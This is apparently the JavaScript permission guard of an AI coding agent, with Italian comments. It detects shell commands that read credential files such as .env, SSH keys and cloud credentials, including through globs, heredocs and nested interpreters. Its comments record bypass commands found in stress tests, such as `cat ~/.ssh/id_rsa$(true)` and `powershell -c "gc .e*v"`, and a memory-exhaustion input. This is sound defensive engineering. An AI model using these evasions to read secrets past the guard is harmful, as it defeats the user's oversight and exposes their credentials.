  xdigit: '0-9A-Fa-f', cntrl: '\\x00-\\x1f', print: ' -~', graph: '!-~',
});
const escapaRegex = (c) => c.replace(/[.*+?^${}()|[\]\\/]/gu, '\\$&');

function parentesiChiusa(g, aperta) {
  let profondita = 0;
  for (let i = aperta; i < g.length; i += 1) {
    if (g[i] === '(') profondita += 1;
    else if (g[i] === ')') { profondita -= 1; if (profondita === 0) return i; }
  }
  return -1;
}

function dividiAlternative(interno) {
  const parti = [];
  let profondita = 0;
  let inizio = 0;
  for (let i = 0; i < interno.length; i += 1) {
    if (interno[i] === '(') profondita += 1;
    else if (interno[i] === ')') profondita -= 1;
    else if (interno[i] === '|' && profondita === 0) { parti.push(interno.slice(inizio, i)); inizio = i + 1; }
  }
  parti.push(interno.slice(inizio));
  return parti;
}

/** `[abc]`, `[!a-c]`, `[^x]`, `[[:digit:]]`: la classe che comincia in `g[i]`, o null se non si chiude (allora `[` è una lettera). */
function traduciClasse(g, i) {
  let j = i + 1;
  let negata = false;
  if (g[j] === '!' || g[j] === '^') { negata = true; j += 1; }
  let corpo = '';
  let primo = true;
  for (; j < g.length; j += 1) {
    const c = g[j];
    if (c === ']' && !primo) return { regex: `[${negata ? '^' : ''}${corpo}]`, fine: j };
    primo = false;
    if (c === '[' && g[j + 1] === ':') {
      const chiusa = g.indexOf(':]', j + 2);
      const nomeClasse = chiusa === -1 ? '' : g.slice(j + 2, chiusa);
      if (CLASSI_POSIX[nomeClasse]) { corpo += CLASSI_POSIX[nomeClasse]; j = chiusa + 1; continue; }
    }
    corpo += c === '\\' || c === ']' || c === '[' || c === '^' ? `\\${c}` : c;
  }
  return null;
}

/**
 * Un segmento CON extglob in una espressione regolare. `@(a|b)` e `?(a|b)` si traducono per davvero; `*(..)`, `+(..)` e `!(..)` valgono
 * «qualunque cosa»: un insieme più LARGO, mai più stretto (chiede di più, mai di meno) e senza ripetizioni annidate, quindi senza il
 * blocco da backtracking esponenziale che `*(a|aa)` darebbe a un'espressione regolare.
 */
function traduciGlob(g) {
  let fuori = '';
  for (let i = 0; i < g.length; i += 1) {
    const c = g[i];
    if ('@?*+!'.includes(c) && g[i + 1] === '(') {
      const fine = parentesiChiusa(g, i + 1);
      if (fine !== -1) {
        const alternative = dividiAlternative(g.slice(i + 2, fine)).map(traduciGlob).join('|');
        fuori += c === '@' ? `(?:${alternative})` : c === '?' ? `(?:${alternative})?` : '[^/]*';
        i = fine;
        continue;
      }
    }
    if (c === '*' || c === JOLLY) { fuori += '[^/]*'; continue; }
    if (c === '?') { fuori += '[^/]'; continue; }
    if (c === '[') {
      const classe = traduciClasse(g, i);
      if (classe) { fuori += classe.regex; i = classe.fine; continue; }
    }
    fuori += escapaRegex(c);
  }
  return fuori;
}

/**
 * Un segmento SENZA extglob in una funzione `nome => booleano`: lettere, `?`, `*` e `[..]`, con l'algoritmo a due puntatori (tempo
 * O(n·m): un `*a*a*a*a*b` scritto dal modello contro un nome lungo non può bloccare il controllo, come farebbe una espressione regolare).
 */
function combaciatoreSemplice(segmento) {
  const atomi = [];
  for (let i = 0; i < segmento.length; i += 1) {
    const c = segmento[i];
    /* il jolly di una sostituzione vale come una stella: un solo atomo per una fila di stelle e jolly */
    if (c === '*' || c === JOLLY) { if (atomi.length === 0 || atomi[atomi.length - 1].t !== 's') atomi.push({ t: 's' }); continue; }
    if (c === '?') { atomi.push({ t: 'q' }); continue; }
    if (c === '[') {
      const classe = traduciClasse(segmento, i);
      if (classe) {
        let regola;
        try { regola = new RegExp(`^${classe.regex}$`, 'i'); } catch { regola = /^[^/]$/u; }
        atomi.push({ t: 'c', regola });
        i = classe.fine;
        continue;
      }
    }
    atomi.push({ t: 'l', lettera: c.toLowerCase() });
  }
  const uno = (atomo, lettera) => atomo.t === 'q' || (atomo.t === 'l' ? lettera.toLowerCase() === atomo.lettera : atomo.regola.test(lettera));
  return (nome) => {
    let i = 0;
    let j = 0;
    let stella = -1;
    let segno = 0;
    while (i < nome.length) {
      if (j < atomi.length && atomi[j].t === 's') { stella = j; j += 1; segno = i; }
      else if (j < atomi.length && uno(atomi[j], nome[i])) { i += 1; j += 1; }
      else if (stella !== -1) { j = stella + 1; segno += 1; i = segno; }
      else return false;
    }
    while (j < atomi.length && atomi[j].t === 's') j += 1;
    return j === atomi.length;
  };
}

/**
 * Il segmento come lo vede la shell. Il punto iniziale va scritto (bash senza `dotglob`); dove la shell è cmd o PowerShell la stella
 * lo prende comunque (`puntiNascosti`). Maiuscole e minuscole uguali: chiedere di più, mai di meno. Se la regola non si compila
 * (un intervallo rovesciato) vale il segmento più largo possibile.
 */
function combaciatoreDelSegmento(segmento, puntiNascosti) {
  /* una sostituzione in testa può valere `.`: lì la regola del punto non vale */
  const nascosto = !puntiNascosti && !segmento.startsWith('.') && !segmento.startsWith(JOLLY);
  let combacia;
  if (/[@?*+!]\(/u.test(segmento)) {
    const molte = segmento.split('*').length - 1 > 3;
    let regola;
    try { regola = new RegExp(`^${molte ? '[^/]*' : traduciGlob(segmento)}$`, 'i'); } catch { regola = /^[^/]*$/u; }
    combacia = (nome) => regola.test(nome);
  } else combacia = combaciatoreSemplice(segmento);
  return (nome) => !(nascosto && nome.startsWith('.')) && combacia(nome);
}

/** I nomi di una cartella e, a parte, quelli che possono essere cartelle (cartelle vere, collegamenti e giunzioni: dove il tipo non si sa, si tiene). */
function elencaDalDisco(cartella) {
  try {
    const voci = elencaSync(cartella, { withFileTypes: true });
    return { nomi: voci.map((v) => v.name), cartelle: new Set(voci.filter((v) => v.isDirectory() || v.isSymbolicLink() || (!v.isFile() && !v.isDirectory())).map((v) => v.name)) };
  } catch (errore) { return { errore: errore?.code ?? 'EIO' }; }
}

/**
 * Espande UNA parola con un glob sui file veri. Torna i percorsi che la shell leggerebbe (come li ha scritti la persona, con i nomi
 * veri al posto dei caratteri jolly), e due fatti: `troppe` (oltre i tetti) e `illeggibile` (una cartella che non si apre per un
 * motivo diverso da «non c'è»). ENOENT/ENOTDIR non sono un problema: il glob non combacia con niente lì.
 */
function candidatiDelGlob(parola, { home, cartella, elenca, puntiNascosti, bilancio }) {
  const normalizzato = conLaHomeEspansa(parola, home);
  if (normalizzato === '' || normalizzato.includes('://')) return { candidati: [], troppe: false, illeggibile: false };
  const segmenti = normalizzato.split('/');
  let stati;
  let da = 0;
  if (segmenti[0] === '') { stati = [{ reale: '/', mostrato: [''] }]; da = 1; }
  else if (/^[A-Za-z]:$/u.test(segmenti[0])) { stati = [{ reale: `${segmenti[0]}/`, mostrato: [segmenti[0]] }]; da = 1; }
  else if (typeof cartella === 'string' && cartella !== '') stati = [{ reale: cartella, mostrato: [] }];
  else return { candidati: [], troppe: false, illeggibile: false };
  let illeggibile = false;
  let ultimo = segmenti.length - 1;
  while (ultimo > 0 && segmenti[ultimo] === '') ultimo -= 1;
  for (let k = da; k < segmenti.length; k += 1) {
    const segmento = segmenti[k];
    if (segmento === '') continue;
    if (segmento === '.' || segmento === '..' || !eUnGlob(segmento)) {
      stati = stati.map((s) => ({ reale: join(s.reale, segmento), mostrato: [...s.mostrato, segmento] }));
      continue;
    }
    const combacia = combaciatoreDelSegmento(segmento, puntiNascosti);
    const nuovi = [];
    for (const s of stati) {
      const chiave = s.reale;
      let voce = bilancio.cache.get(chiave);
      if (voce === undefined) {
        if (bilancio.cartelle >= TETTI_GLOB_SEGRETI.cartelle) return { candidati: [], troppe: true, illeggibile };
        /* v5: un tetto di TEMPO oltre a quello di cartelle (il desktop serve ogni sessione da un processo solo: mezzo secondo fermo è troppo). Speso: si chiede. */
        if (bilancio.orologio() > bilancio.scadenza) return { candidati: [], troppe: true, illeggibile };
        bilancio.cartelle += 1;
        voce = elenca(chiave) ?? { errore: 'EIO' };
        bilancio.cache.set(chiave, voce);
      }
      if (voce.errore) { if (voce.errore !== 'ENOENT' && voce.errore !== 'ENOTDIR') illeggibile = true; continue; }
      /* v5: un segmento che non è l'ultimo porta solo a cartelle (o collegamenti): i file non si aprono, e non si tenta di elencarli */
      const soloCartelle = k < ultimo && voce.cartelle instanceof Set ? voce.cartelle : null;
      for (const nomeVoce of voce.nomi ?? []) {
        bilancio.nomi += 1;
        if (bilancio.nomi > TETTI_GLOB_SEGRETI.nomi) return { candidati: [], troppe: true, illeggibile };
        if (soloCartelle && !soloCartelle.has(nomeVoce)) continue;
        if (!combacia(nomeVoce)) continue;
        nuovi.push({ reale: join(s.reale, nomeVoce), mostrato: [...s.mostrato, nomeVoce] });
      }
    }
    stati = nuovi;
    if (stati.length === 0) break;
  }
  return { candidati: stati.map((s) => s.mostrato.join('/')), troppe: false, illeggibile };
}

/**
 * Il corpo di un heredoc è testo: la shell non espande mai i caratteri jolly lì dentro (con il delimitatore fra virgolette non espande
 * niente; senza, espande solo variabili e `$(..)`). Per questo passo si toglie, e uno script Python o un README di cento righe con
 * `import *` e `* voce` non apre cento cartelle né chiede per ogni asterisco. ⛔ Due eccezioni, perché lì il corpo è un programma:
 * un heredoc che alimenta una SHELL (`bash <<'X'`), e un corpo senza virgolette che contiene `$(..)` o apici inversi (si eseguono).
 * Un heredoc che non si chiude non si tocca.
 */
/*
 * ⛔ R4 della revisione del blocco permessi (04/11/2026, su S6): la shell si cercava solo PRIMA del `<<`, e il `<<` anche nei commenti e
 *   fra virgolette. `cat <<'X' | bash` (il corpo va a una shell DOPO il delimitatore) e `# <<'X'` (nessun heredoc: le righe dopo sono
 *   comandi veri) toglievano il corpo e con lui il tetto «troppo complesso». Ora il `<<` conta solo fuori dalle virgolette e prima di un
 *   commento, e una pipe verso una shell dopo il delimitatore vuol dire «heredoc che alimenta una shell». Come Hermes, che tiene i corpi
 *   di shell («shell execution via heredoc», `tools/approval_detection.py:440-442` e `:1010-1011`, clone 01/11), e come il pavimento
 *   dei comandi qui, che salta i commenti con `eInizioCommento` (`kernel/pavimento-comandi.mjs:133`). Nel dubbio il corpo resta: si
 *   chiede come prima di S6, solo fuori dall'Accesso pieno.
 */
const SHELL_DOPO_UNA_PIPE = /\|&?.*(?:^|[\s\\/|;&(])(?:(?:ba|z|da|k|c|fi|a)?sh|pwsh|powershell|cmd)(?:\.exe)?(?=$|[\s;|&)])/iu;
function heredocDellaRiga(riga) {
  let apice = '';
  for (let j = 0; j < riga.length; j += 1) {
    const c = riga[j];
    if (apice) { if (c === apice) apice = ''; continue; }
    if (c === "'" || c === '"') { apice = c; continue; }
    if (c === '#' && (j === 0 || /[\s;|&(]/u.test(riga[j - 1]))) return null;
    if (c === '<' && riga[j + 1] === '<' && riga[j + 2] !== '<' && riga[j - 1] !== '<') {
      const trovato = /^<<-?\s*(['"]?)([A-Za-z_][\w-]*)\1/u.exec(riga.slice(j));
      if (trovato) return { index: j, fine: j + trovato[0].length, 1: trovato[1], 2: trovato[2] };
    }
  }
  return null;
}
function senzaCorpiDiHeredoc(testo) {
  const righe = String(testo ?? '').split('\n');
  const fuori = [];
  for (let i = 0; i < righe.length; i += 1) {
    const riga = righe[i];
    fuori.push(riga);
    const heredoc = heredocDellaRiga(riga);
    if (!heredoc || /\b(?:ba|z|da|k|c|fi|a)?sh\b|\bpwsh\b|\bpowershell\b|\bcmd\b/iu.test(riga.slice(0, heredoc.index))) continue;
    if (SHELL_DOPO_UNA_PIPE.test(riga.slice(heredoc.fine))) continue;
    let fine = -1;
    for (let k = i + 1; k < righe.length; k += 1) if (righe[k].trim() === heredoc[2]) { fine = k; break; }
    if (fine === -1) continue;
    const siEsegue = heredoc[1] === '' && righe.slice(i + 1, fine).some((r) => r.includes('$(') || r.includes('`'));
    if (!siEsegue) i = fine;
  }
  return fuori.join('\n');
}

/**
 * I comandi DENTRO `$(..)` e fra apici inversi, ovunque stiano (anche fra doppi apici): la shell li esegue, quindi si esaminano come comandi a sé.
 * Nella parola che li contiene valgono il jolly (`paroleDellaShell`); qui si guarda il loro testo.
 */
function sostituzioniDiComando(t) {
  const dentro = [];
  for (let i = 0; i < t.length; i += 1) {
    if (t[i] === '\\') { i += 1; continue; }
    if (t[i] === "'" ) { const fine = t.indexOf("'", i + 1); if (fine === -1) break; i = fine; continue; }
    if (t[i] === '$' && t[i + 1] === '(') {
      const fine = chiusaBilanciata(t, i + 1, '(', ')');
      dentro.push(t.slice(i + 2, fine === -1 ? t.length : fine));
      if (fine === -1) break;
      i = fine;
      continue;
    }
    if (t[i] === '`') {
      const fine = t.indexOf('`', i + 1);
      dentro.push(t.slice(i + 1, fine === -1 ? t.length : fine));
      if (fine === -1) break;
      i = fine;
    }
  }
  return dentro;
}

/*
 * ⛔ Dalla revisione del bugfixer (16/10/2026, preesistente): un glob dentro le virgolette di un INTERPRETE ANNIDATO non chiedeva —
 *   `powershell -c "gc .e*v"`, `bash -c 'cat .e*v'`, `cmd /c "type .e*v"` leggevano il `.env` (PowerShell davvero). Le virgolette
 *   impediscono il glob al primo livello, ed è giusto; ma quel testo è un COMANDO che l'interprete rileggerà. ⇒ Si estrae e si giudica
 *   come un comando, con la stessa ricorsione (e lo stesso tetto) delle sostituzioni `$(…)`. Come Codex, che apre `bash -lc`/`-c`
 *   (`codex-rs/shell-command/src/bash.rs:110`) e `powershell -Command`/`-c` (`powershell.rs:56-64`); in più qui i prefissi che
 *   PowerShell accetta (`-co`, `-comm`…, senza elenco: vedi sotto), `-EncodedCommand` decodificato (UTF-16LE, base64) e `cmd /c` `/k` `/r`.
 */
const INTERPRETI_SHELL = new Set(['sh', 'bash', 'zsh', 'dash', 'ksh', 'mksh', 'fish']);
const OPZIONE_CODIFICATA_PS = /^-(?:e|ec|en|enc|enco|encod|encode|encoded|encodedc|encodedco|encodedcom|encodedcomm|encodedcomma|encodedcomman|encodedcommand)$/iu;
/*
 * ⛔ Buchi della guardia (03/11/2026 notte, misurato sul codice di beec27135): ogni interprete trovato ricopiava TUTTO il resto del comando, e `'bash -c '.repeat(20000)`
 *   (160 mila caratteri) esauriva i 4 GB di memoria del processo, cioè fermava il server di tutte le sessioni; con 2.000 ripetizioni ci voleva quasi un secondo.
 *   ⇒ Al più `INTERPRETI_MASSIMI` testi annidati per livello; oltre, la lista porta `troppi` e chi la usa chiede. Un comando vero ne ha uno o due.
 */
const INTERPRETI_MASSIMI = 16;
const NOMI_CHE_RILEGGONO = new Set(['iex', 'invoke-expression', 'powershell', 'pwsh', 'cmd']);
/* la stessa forma di `VARIABILE_DI_CMD`, cercata ovunque: c'è almeno una variabile di cmd? */
const UNA_VARIABILE_DI_CMD = new RegExp(VARIABILE_DI_CMD.source, 'u');
const haVariabiliDiCmd = (testo) => UNA_VARIABILE_DI_CMD.test(testo);
function comandiDegliInterpreti(testo) {
  const lette = paroleDellaShell(testo);
  const parole = lette.map((p) => p.testo);
  const interni = [];
  for (let i = 0; i < parole.length; i += 1) {
    if (interni.length >= INTERPRETI_MASSIMI) {
      const fuori = interni.filter((x) => x.trim() !== '');
      fuori.troppi = true;
      return fuori;
    }
    const nome = nomeDelComando(parole[i]);
    if (!INTERPRETI_SHELL.has(nome) && !NOMI_CHE_RILEGGONO.has(nome)) continue;
    /* il resto si copia solo per un interprete: copiarlo per ogni parola costava un tempo quadratico (2 secondi su 200 mila caratteri, misurati) */
    /*
     * ⛔ Blocco dopo (S3 della revisione di Performance su 62b70c142, 04/11/2026): il resto è solo il SEGMENTO dell'interprete, fino al primo `;` `&` `|` `(` `)`
     *   o a capo fuori dagli apici. Prima era tutto il resto della riga, e `bash -c "echo 0" && bash -c "echo 1" && …` cinque volte diventava cinque livelli
     *   uno dentro l'altro: oltre il quarto si chiedeva, e cinque comandi innocui davano una carta. Il separatore lo consuma la shell di FUORI prima di lanciare
     *   l'interprete (bash, manuale 3.2.4; `cmd /?`: `&&` fuori dagli apici); ciò che sta dopo si legge comunque al primo livello. Gli argomenti dopo il testo
     *   (`$0`, `$1` di bash, le parole che PowerShell unisce al `-Command`) restano nel segmento, come prima. ⛔ Resta, detto: oltre `INTERPRETI_MASSIMI`
     *   interpreti nello stesso testo si chiede ancora. Fonti: `FONTI-GUARDIA-BLOCCO-DOPO-2026-11-04.md` (bash «Invoking Bash», about_Pwsh,
     *   `CommandLineParameterParser.cs:1617`, Codex `bash.rs:106-119`, mvdan/sh `nodes.go:363-366`).
     */
    let fine = i + 1;
    while (fine < lette.length && lette[fine].segmento === lette[i].segmento) fine += 1;
    const resto = parole.slice(i + 1, fine);
    if (INTERPRETI_SHELL.has(nome)) {
      /*
       * Riverifica del bugfixer (16/10/2026 notte): bash esegue il primo argomento che NON è un'opzione dopo `-c` (`bash -c -- '…'`,
       * `-c -e '…'`, `-c -x '…'` girano davvero), e gli argomenti che seguono diventano `$0`, `$1`… (`bash -c 'cat "$1"' _ .env`).
       * ⇒ Si rilegge TUTTO ciò che segue `-c`, come per PowerShell. In più `fish --command '…'` e `--command='…'` (le parole della
       * shell staccano già il valore dopo `=`: un ramo a parte per `--command=` era un mutante equivalente, provato).
       */
      const k = resto.findIndex((p) => /^-[A-Za-z]*c[A-Za-z]*$/u.test(p) || /^--command$/iu.test(p));
      if (k !== -1) interni.push(resto.slice(k + 1).join(' '));
    } else if (nome === 'iex' || nome === 'invoke-expression') {
      /* dentro PowerShell, `iex '…'` / `Invoke-Expression '…'` esegue il testo che riceve: si rilegge come un comando */
      interni.push(resto.join(' '));
    } else if (nome === 'powershell' || nome === 'pwsh') {
      const ke = resto.findIndex((p) => OPZIONE_CODIFICATA_PS.test(p));
      if (ke !== -1 && resto[ke + 1]) {
        try { interni.push(Buffer.from(resto[ke + 1], 'base64').toString('utf16le')); } catch { /* non è base64: niente da rileggere */ }
      }
      /*
       * Si rilegge TUTTO ciò che segue `powershell`, senza le virgolette: col `-Command` (`-c`, `-co`, `-comm`… i prefissi che
       * PowerShell accetta) e senza opzione (il `-Command` di serie) il testo del comando è lì dentro. Le opzioni e i loro valori
       * (`-NoProfile`, `-ExecutionPolicy Bypass`, il base64 di `-EncodedCommand`) vi finiscono come parole in più: innocue, perché il
       * giudizio guarda i pezzi uno per uno. Riconoscere `-Command` coi suoi prefissi, o saltare le opzioni, non cambiava nessun esito
       * (due mutanti equivalenti, provati il 16/10): per questo non c'è.
       * Riverifica del bugfixer: un blocco di script (`& {gc .e*v}`, `. {…}`) si rilegge senza le graffe, che altrimenti restano
       * attaccate alle parole (`.e*v}` non è più il nome di nessun file). ⛔ Restano fuori, dichiarate, le forme CALCOLATE
       * (`$x = '.e*v'; gc $x`, stringhe composte): a parole non si sa che cosa varranno.
       */
      interni.push(resto.join(' ').replace(/[{}]/gu, ' '));
    } else if (nome === 'cmd') {
      /* `/c` anche attaccato al testo che segue (`cmd /c"type .e*v"`, che cmd esegue), e `//c`: da Git Bash si scrive così, perché
         MSYS trasformerebbe `/c` in un percorso (riverifica del bugfixer, 17/10/2026) */
      const k = resto.findIndex((p) => /^\/{1,2}[ckr]/iu.test(p));
      if (k !== -1) interni.push([resto[k].replace(/^\/{1,2}[ckr]/iu, ''), ...resto.slice(k + 1)].join(' '));
    }
  }
  return interni.filter((x) => x.trim() !== '');
}

/** I comandi che stampano soltanto i loro argomenti, in bash, cmd e PowerShell (F-P-004c). */
const SOLO_STAMPA = new Set(['echo', 'printf', 'write-output', 'write-host']);
/** `C:\\x\\Echo.EXE` → `echo`: il nome del comando senza cartella, estensione e maiuscole. */
function nomeDelComando(comando) {
  return String(comando ?? '').split(/[\\/]/u).pop().toLowerCase().replace(/\.(?:exe|cmd|bat|com)$/u, '');
}

/** Il passo delle parole della shell: stessa risposta di `nominaUnSegreto`, o null. */
function nominaUnSegretoPerGlob(testo, { home, cartella, elenca, puntiNascosti, orologio, bilancio: ereditato, profondita = 0, leggiTesta }) {
  /* REV-ESEMPI-02/05 (14/10/2026): un nome espanso da un jolly (`cat *.example`) o liberato dalle virgolette (`cat "my dir/.env.example"`)
     che è un file d'esempio si guarda anche DENTRO, come la parola scritta per intero. */
  const esempio = (percorso) => esempioConUnaChiave(percorso, { cartella, home, ...(leggiTesta ? { leggiTesta } : {}) });
  const bilancio = ereditato ?? { cartelle: 0, nomi: 0, cache: new Map(), orologio, scadenza: orologio() + TETTI_GLOB_SEGRETI.millisecondi };
  /* v5: prima i comandi dentro le sostituzioni (al massimo quattro livelli: oltre, si chiede) */
  const degliInterpreti = comandiDegliInterpreti(senzaCorpiDiHeredoc(testo));
  /* buchi della guardia: oltre il tetto degli interpreti (`bash -c ` ripetuto ventimila volte esauriva la memoria del server) si chiede */
  /* blocco dopo (punto 3): ogni uscita da un tetto porta `perche: 'troppo-complesso'`, e la carta lo dice; il `percorso` resta quello di prima, e la chiave del consenso porta il perché (decisione 107) */
  if (degliInterpreti.troppi) return { classe: 'segreto', percorso: String(testo).trim().slice(0, 120), perche: 'troppo-complesso' };
  for (const interno of [...sostituzioniDiComando(senzaCorpiDiHeredoc(testo)), ...degliInterpreti]) {
    if (profondita >= 4) return { classe: 'segreto', percorso: interno.slice(0, 120), perche: 'troppo-complesso' };
    const trovato = nominaUnSegreto(interno, { home }) ?? nominaUnSegretoPerGlob(interno, { home, cartella, elenca, puntiNascosti, orologio, bilancio, profondita: profondita + 1 });
    if (trovato) return trovato;
  }
  /* il jolly non si mostra a una persona: al suo posto `…` */
  const prudente = (parola) => ({ classe: 'segreto', percorso: parola.split(JOLLY).join('…'), perche: 'troppo-complesso' });
  /*
   * F-P-004 (S1, stress test della CLI 0.5.5, 12/10/2026): `type .\.e*v` e `type keys\id_*` leggevano i segreti, perché la sola lettura di bash
   * fa di `\` un escape (`..e*v`, `keysid_*`), mentre cmd e PowerShell lo usano come separatore. Lo stesso testo si legge nelle DUE grammatiche
   * e basta che una nomini un segreto. La seconda lettura si aggiunge solo se il testo ha una `\` (altrimenti è identica).
   */
  const senzaHeredoc = senzaCorpiDiHeredoc(testo);
  const letture = paroleDellaShell(senzaHeredoc);
  /* F2 dei buchi della guardia (03/11/2026 notte): la lettura di cmd e PowerShell serve anche quando c'è una variabile di cmd (`type .e%x%v`), e lì la variabile vale il jolly */
  if (senzaHeredoc.includes('\\') || haVariabiliDiCmd(senzaHeredoc)) letture.push(...paroleDellaShell(senzaHeredoc, { barraDiWindows: true, variabiliDiCmd: true }));
  for (const { testo: scritta, chiamata, comando } of letture) {
    if (chiamata) continue;
    /* buchi della guardia (S3): le sequenze `{x..y}` si scrivono per esteso prima di tutto, come in bash e come nella guardia dei biglietti (`formeDellaParola`) */
    const { parole, troppe, testo: parola } = formeDellaParola(scritta);
    /* una parola che è SOLO una sostituzione (`$FILE`, `"$X"`) può valere qualunque cosa: non si chiede per lei (dichiarato), solo per quelle che
       hanno almeno due caratteri scritti di loro (`.e${X}nv`, `${X}env`) */
    if (parola.includes(JOLLY) && parola.split(JOLLY).join('').replace(/[*?[\]/]/gu, '').length < 2) continue;
    if (troppe) return prudente(parola);
    for (const p of parole) {
      if (!eUnGlob(p)) {
        /* v5: la parola dopo la rimozione delle virgolette (`.e""nv` = `.env`) passa dalla stessa grammatica di un nome scritto per intero */
        const classe = classeDelPezzo(p, home);
        if (classe) return { classe, percorso: p };
        const conChiave = esempio(p);
        if (conChiave) return conChiave;
        continue;
      }
      /* F-P-004c (S3, stress test della CLI 0.5.5, 12/10/2026): `echo import * from fs` era rifiutato perché il `*` nudo si espandeva su
         `.env`. Un comando che STAMPA soltanto i suoi argomenti (al più i NOMI dei file, mai il contenuto) non legge niente: per lui i jolly
         non si espandono. Un nome scritto per intero (`echo x > .env`) e i comandi dentro `$(..)` restano giudicati come prima. */
      if (SOLO_STAMPA.has(nomeDelComando(comando))) continue;
      const trovati = candidatiDelGlob(p, { home, cartella, elenca, puntiNascosti, bilancio });
      for (const candidato of trovati.candidati) {
        const classe = classeDelPezzo(candidato, home);
        if (classe) return { classe, percorso: candidato };
        const conChiave = esempio(candidato);
        if (conChiave) return conChiave;
      }
      if (trovati.troppe || trovati.illeggibile) return prudente(p);
    }
  }
  return null;
}

/**
 * ⛔⛔⛔ CASO 1 — il testo NOMINA un percorso della classe dichiarata?
 * Vale sia per un comando intero (`cat ~/.ssh/id_rsa`) sia per un percorso solo
 * (`~/.aws/credentials`): un percorso è un comando di un pezzo solo.
 *
 * @returns {null | {classe: 'segreto'|'portachiavi', percorso: string}} `percorso` è il pezzo
 * COME LA PERSONA LO VEDRÀ, non risolto: chi risponde deve riconoscere ciò che ha davanti.
 */
export function nominaUnSegreto(testo, {
  home = homeDiSistema(), cartella, espandi = false, elenca = elencaDalDisco, puntiNascosti = process.platform === 'win32', orologio = () => performance.now(), leggiTesta,
} = {}) {
  const intero = String(testo ?? '');
  if (intero.trim() === '') return null;
  for (const frase of PERCORSI_SEGRETI.frasiPortachiavi) {
    if (frase.test(intero)) return { classe: 'portachiavi', percorso: intero.trim() };
  }
  for (const { pezzo, chiamata } of pezziConSeguito(intero)) {
    /* Ticket C-005 (01/10/2026): `s.key()` in uno script è un metodo, non il file `s.key`. Solo il pezzo seguito SUBITO da `(`. */
    /* Revisione avversariale 07/10 (R-5): `nome$(…)` è una sostituzione di comando incollata a una parola, non una chiamata:
       il guscio apre `nome`, e `cat ~/.ssh/id_rsa$(true)` leggeva il segreto senza fermarsi. */
    /* Revisione del bugfixer del desktop (08/10/2026, provata su un bash vero): una chiamata vera ha una lettera, una cifra o `_` subito
       prima di `(` (`s.key()`). Un carattere di pattern lì è un'altra cosa: in bash con extglob `*() ?() @() +() !()` ESPANDONO NEL FILE
       STESSO, e `cat ~/.ssh/id_rsa*()` leggeva il segreto senza chiedere. Si controlla il pezzo togliendo quel carattere finale (così
       anche `.env*()` si riconosce). Residuo dichiarato: non è un parser di shell; i qualificatori di zsh come `id_rsa(.)` non si leggono. */
    if (chiamata && /[A-Za-z0-9_]$/u.test(pezzo)) continue;
    const classe = classeDelPezzo(chiamata ? pezzo.replace(/[$*?+@!]+$/u, '') : pezzo, home);
    if (classe) return { classe, percorso: pezzo.replace(/^["'`]+/, '').replace(/["'`]+$/, '') };
  }
  /* C-005 terzo giro (08/10/2026): solo per un comando di shell, dopo il passo sul testo, e solo se c'è una graffa o un carattere jolly.
     v5: anche se c'è un apice, una barra rovescia, un `$`, un apice inverso o `^` (cmd): la shell li toglie o li sostituisce prima di aprire il file. */
  if (espandi && (/[*?[{'"\\$`^]|[@+!]\(/u.test(intero) || haVariabiliDiCmd(intero) || comandiDegliInterpreti(intero).length > 0)) {
    /* Un modulo dentro un cancello di sicurezza non lancia: se il passo dei glob si rompe per un motivo che non so, CHIEDE (mai in silenzio). */
    try { return nominaUnSegretoPerGlob(intero, { home, cartella, elenca, puntiNascosti, orologio, ...(leggiTesta ? { leggiTesta } : {}) }); } catch { return { classe: 'segreto', percorso: intero.trim().slice(0, 120), perche: 'troppo-complesso' }; }
  }
  return null;
}

/**
 * ⛔⛔⛔ CASO 2 — IL CONFINE STRETTO: il percorso esce dal workspace E finisce dentro qualcosa
 * di NASCOSTO (un segmento che comincia con `.`).
 *
 * ⛔ Sono DUE condizioni, e servono entrambe. Non «tutto ciò che esce dal workspace» (un
 * `cat ../fratello/note.txt` è lavoro normale) e non «tutto ciò che sta sotto la home»
 * (`echo $HOME` non tocca niente). Ogni domanda in più addestra a rispondere sì senza
 * leggere — e una domanda a cui si risponde sì senza leggere non protegge da niente.
 */
export function esceDalWorkspaceVersoUnNascosto(percorso, { cartella, home = homeDiSistema() } = {}) {
  const normalizzato = conLaHomeEspansa(percorso, home);
  if (normalizzato === '' || normalizzato.includes('://')) return null;
  // Senza una radice non si può dire «fuori»: nessun innesco, mai un falso allarme.
  if (typeof cartella !== 'string' || cartella === '') return null;
  // Un pezzo che non porta un separatore non è un percorso: `$HOME` non espansa, `--flag`, `npm`.
  if (!/[\\/]/u.test(String(percorso ?? '')) && !String(percorso ?? '').trim().startsWith('~')) return null;
  let radice;
  let assoluto;
  try {
    radice = risolvi(cartella);
    assoluto = risolvi(radice, normalizzato);
  } catch { return null; }
  if (isPathInside(radice, assoluto)) return null;
  const segmenti = segmentiDi(assoluto.replace(/\\/g, '/'));
  /*
   * ⛔⛔⛔ B3 (17/09/2026) — l'esenzione `.pub` vince ANCHE qui, non solo sulla classe.
   * Prima no, e il risultato era una incoerenza: il commento di `esenzioniOvunque` portava come
   * esempio `~/.ssh/id_rsa.pub`, e proprio lì l'esenzione era inerte perché il confine chiedeva
   * lo stesso. Una chiave pubblica è pubblica ovunque stia; chiedere per lei insegna a cliccare
   * sì, e la volta che conta (`id_rsa`, senza `.pub`) la persona clicca sì per abitudine.
   * ⛔ Solo per il FILE, mai per la cartella: `ls ~/.ssh` elenca anche ciò che pubblico non è,
   *   e infatti resta un segreto per via della classe, che corre prima di questo controllo.
   */
  const ultimo = segmenti[segmenti.length - 1] ?? '';
  if (PERCORSI_SEGRETI.esenzioniOvunque.some((e) => ultimo.toLowerCase().endsWith(e))) return null;
  const nascosto = segmenti.find((s) => s.startsWith('.'));
  if (!nascosto) return null;
  return { classe: 'fuori-workspace-nascosto', percorso: String(percorso).trim(), nascosto };
}

/**
 * ⛔⛔⛔ D2 (owner 03/10/2026, «Chiedere sempre, credenziali sempre») — CASO 3, SOLO PER LE LETTURE: il percorso di
 * `leggi` o di `elenca` esce dalla cartella della sessione. Una lettura fuori dal progetto chiede, nascosta o no.
 *
 * Il difetto misurato dallo stress test della CLI (03/10): `elenca "C:/Users/<persona>"` passava senza domanda e
 * metteva nel contesto `.ssh/id_ed25519`, `.claude/.credentials.json`, `.codex/auth.json`; `leggi` apriva i file
 * dell'app desktop in `AppData`. Il controllo era solo su `..` (`RISALITA`), cioè sulla PAROLA, non sul posto.
 * Come fanno gli altri (letto il 03/10): OpenCode chiede `external_directory` per read/glob/grep/list fuori dal
 * progetto, di serie `"*": "ask"` (`tool/external-directory.ts`, `agent/agent.ts:122`); Claude Code legge senza
